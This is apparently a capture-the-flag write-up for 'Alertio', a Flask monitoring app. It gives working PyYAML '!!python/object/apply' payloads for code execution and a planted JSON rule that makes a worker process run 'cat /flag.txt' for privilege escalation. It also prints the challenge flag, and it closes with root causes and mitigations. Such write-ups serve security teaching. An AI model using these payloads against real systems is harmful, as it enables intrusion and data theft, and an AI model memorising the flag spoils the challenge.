
# Alertio — Unsafe YAML Deserialization to Worker-Level RCE

**Category:** Web Exploitation / Deserialization / Privilege Boundary Abuse

**Flag:** `WEBVERSE{b64d9d9e73980f1e14c5b4e653b719ab}`

## 1. Overview

Alertio is a Flask-based monitoring console that uses a separate worker process to evaluate monitoring rules.

The exploitation chain:

1. Exploit unsafe YAML deserialization to achieve RCE as the web application user.
2. Discover that the web user cannot directly read `/flag.txt`.
3. Use web-level RCE to write a malicious JSON rule into the shared `rules.d` directory.
4. Wait for the worker to evaluate and execute the rule.
5. Retrieve the flag through the monitoring API.

The key issue was the trust boundary between the web application and the background worker.

## 2. Enumeration

Important routes:

```text
/
/rules
/rules/new
/rules/import
/monitors/<id>
/policies/<id>
/help
/api/alerts
```

The monitor creation form allowed only predefined actions:

- `log`
- `slack`
- `email`
- `webhook`

Trying an arbitrary action such as `shell` returned:

```text
Invalid metric, operator, or action.
```

The documentation mentioned that:

- Rules are created through the web console.
- Rules are stored as individual files.
- A separate worker evaluates those files.
- Actions execute on the worker, not in the web application.

This suggested investigating the interaction between the web process and worker.

## 3. Stage One — Unsafe YAML Deserialization

The policy import endpoint accepted YAML input.

A normal policy looked like:

```yaml
name: TestPolicy1
message: hello benign message
action: log
severity: high
```

### 3.1 Confirming Code Execution

I tested Python-specific YAML tags using `subprocess.check_output`:

```yaml
name: RCECheck1
message: hi
action: log
extra: !!python/object/apply:subprocess.check_output [['id']]
```

The policy page displayed:

```text
extra: b'uid=1101(web) gid=1101(web) groups=1101(web),999(alertio)\n'
```

This confirmed that Python code was executed during YAML deserialization.

A shell-based payload provided further confirmation:

```yaml
name: ShellTest
message: hi
action: log
extra: !!python/object/apply:subprocess.check_output [['sh','-c','ls -la /opt/alertio; env | sort; id']]
```

The output confirmed execution as the `web` user.

### 3.2 Identifying the Vulnerable Code

Inspecting the application source through the achieved RCE revealed that the import handler effectively used:

```python
data = yaml.unsafe_load(raw)
```

The rule creation handler validated actions and generated rules using predefined notifier commands:

```python
write_rule({
    "name": name,
    "metric": metric,
    "op": op,
    "threshold": threshold,
    "action": action,
    "command": NOTIFIERS[action],
    "enabled": True,
})
```

Although the normal interface did not allow arbitrary commands, web-level RCE allowed direct modification of files in the rule directory.

## 4. Why Web RCE Alone Was Not Enough

The flag file had restrictive permissions:

```text
-rw------- 1 worker worker 43 /flag.txt
```

Attempting to read it as the web user failed:

```text
cat: /flag.txt: Permission denied
```

The application and evaluation worker ran under different users:

- Web application: `web`
- Evaluation worker: `worker`

Therefore, I needed to make the worker execute a command on my behalf.

## 5. Stage Two — Abusing the Worker Rule Directory

The worker loaded JSON files from:

```python
RULES_DIR = "/opt/alertio/rules.d"
```

Its evaluation logic was approximately:

```python
for f in glob(os.path.join(RULES_DIR, "*.json")):
    rule = json.load(open(f))

    if fires(reading(rule["metric"]), rule["op"], rule["threshold"]):
        command = rule.get("command", "")
        r = subprocess.run(
            command,
            shell=True,
            capture_output=True,
            text=True
        )
        output = r.stdout + r.stderr
```

The command output was stored in `results.json` and exposed through the dashboard and API.

### 5.1 Creating a Malicious Rule

Using YAML deserialization RCE, I wrote a new JSON rule to:

```text
/opt/alertio/rules.d/pwn.json
```

Rule content:

```json
{
  "id": "pwnrule1",
  "name": "PwnRule",
  "metric": "cpu",
  "op": ">",
  "threshold": 1,
  "action": "log",
  "command": "id; echo ---; cat /flag.txt",
  "enabled": true
}
```

The rule used the CPU metric with a threshold of `1`.

At the time of testing, the CPU reading was `42`, so the condition `42 > 1` was satisfied.

To avoid quoting problems, I Base64-encoded the JSON locally and decoded it on the target:

```bash
echo '<BASE64_JSON>' | base64 -d > /opt/alertio/rules.d/pwn.json
```

This command was executed through the previously obtained web-level RCE.

## 6. Flag Retrieval

The worker evaluated rules periodically, approximately every five seconds.

After waiting around 5–6 seconds, I queried the alerts API:

```bash
curl -s https://948409e2-8469-alertio-7e690.mystery-challenges.webverselabs-pro.com/api/alerts
```

The malicious rule appeared in the response:

```json
{
  "name": "PwnRule",
  "output": "uid=1102(worker) gid=1102(worker) groups=1102(worker),999(alertio)\n---\nWEBVERSE{b64d9d9e73980f1e14c5b4e653b719ab}"
}
```

The command was now running as `worker`, allowing it to read the protected flag file.

## 7. Root Cause

The challenge combined multiple security weaknesses:

1. **Unsafe YAML Deserialization:** The application used `yaml.unsafe_load()` on user-controlled input, enabling arbitrary Python code execution.
2. **Excessive Filesystem Access:** The web process could write files into the directory consumed by the worker.
3. **Untrusted Command Execution:** The worker executed the `command` field from rule files using `subprocess.run(..., shell=True)`.
4. **Insufficient Trust-Boundary Validation:** The worker trusted rule files that could be modified by the lower-privileged web process.

## 8. Mitigation

- Use `yaml.safe_load()` for untrusted YAML input.
- Validate deserialized data against a strict schema.
- Reject unexpected fields in imported policies.
- Never execute generic shell commands from user-controlled rule files.
- Restrict worker actions to predefined, vetted notifier implementations.
- Avoid sharing a writable rule directory between processes with different privilege levels.
- Apply strict filesystem permissions and ownership to rule files.
- Consider authenticating or signing rules before the worker accepts them.

## 9. Key Takeaway

This challenge demonstrates how an initial web vulnerability can become much more impactful when combined with insecure inter-process trust.

The YAML deserialization flaw provided code execution as the web user, but the shared rule directory created a path to execute commands as the worker user.

The final impact came from the combination of unsafe deserialization, writable shared resources, and command execution by a separate process.
